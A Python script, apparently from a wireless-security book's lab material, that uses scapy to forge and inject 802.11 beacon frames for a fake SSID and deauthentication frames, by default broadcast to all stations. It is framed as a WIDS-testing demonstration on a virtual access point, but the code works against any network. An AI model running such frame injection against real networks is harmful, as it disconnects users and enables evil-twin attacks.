#!/usr/bin/env python3
"""inject-scapy.py - forge and inject two 802.11 management frames with scapy.

Lab use only (mac80211_hwsim). Builds, from scratch, a Beacon advertising a
fake SSID and a Deauthentication frame, and injects each from a monitor
interface (RadioTap() / Dot11(...) written to the monitor socket - the path
Chapter 17.3 describes). Forging a beacon or a deauth is exactly how the
evil-twin and deauth-flood tools of Chapter 18 work; this demonstrates the
mechanics against the lab's own virtual AP so a WIDS can be tested. Never run
against a network you do not own.

Usage: inject-scapy.py IFACE [BSSID] [STA]

Run with python3 -I so the untrusted current directory is not on sys.path.
SPDX-License-Identifier: BSD-3-Clause
"""
import sys

from scapy.all import (
    Dot11,
    Dot11Beacon,
    Dot11Deauth,
    Dot11Elt,
    RadioTap,
    sendp,
)

BCAST = "ff:ff:ff:ff:ff:ff"


def main():
    if len(sys.argv) < 2:
        print("usage: inject-scapy.py IFACE [BSSID] [STA]", file=sys.stderr)
        return 2
    iface = sys.argv[1]
    bssid = sys.argv[2] if len(sys.argv) > 2 else "02:00:00:00:0b:ad"
    sta = sys.argv[3] if len(sys.argv) > 3 else BCAST

    # a forged beacon for SSID "lab-forged" (type 0, subtype 8)
    beacon = (
        RadioTap()
        / Dot11(type=0, subtype=8, addr1=BCAST, addr2=bssid, addr3=bssid)
        / Dot11Beacon(cap="ESS+privacy")
        / Dot11Elt(ID="SSID", info=b"lab-forged")
        / Dot11Elt(ID="DSset", info=b"\x06")
    )
    sendp(beacon, iface=iface, count=5, inter=0.05, verbose=0)
    print(f"injected 5 forged beacons (SSID lab-forged, BSSID {bssid}) on {iface}")

    # a forged deauth (reason 7: class-3 frame from nonassociated STA)
    deauth = (
        RadioTap()
        / Dot11(addr1=sta, addr2=bssid, addr3=bssid)
        / Dot11Deauth(reason=7)
    )
    sendp(deauth, iface=iface, count=3, inter=0.05, verbose=0)
    print(f"injected 3 forged deauth frames ({bssid} -> {sta}) on {iface}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
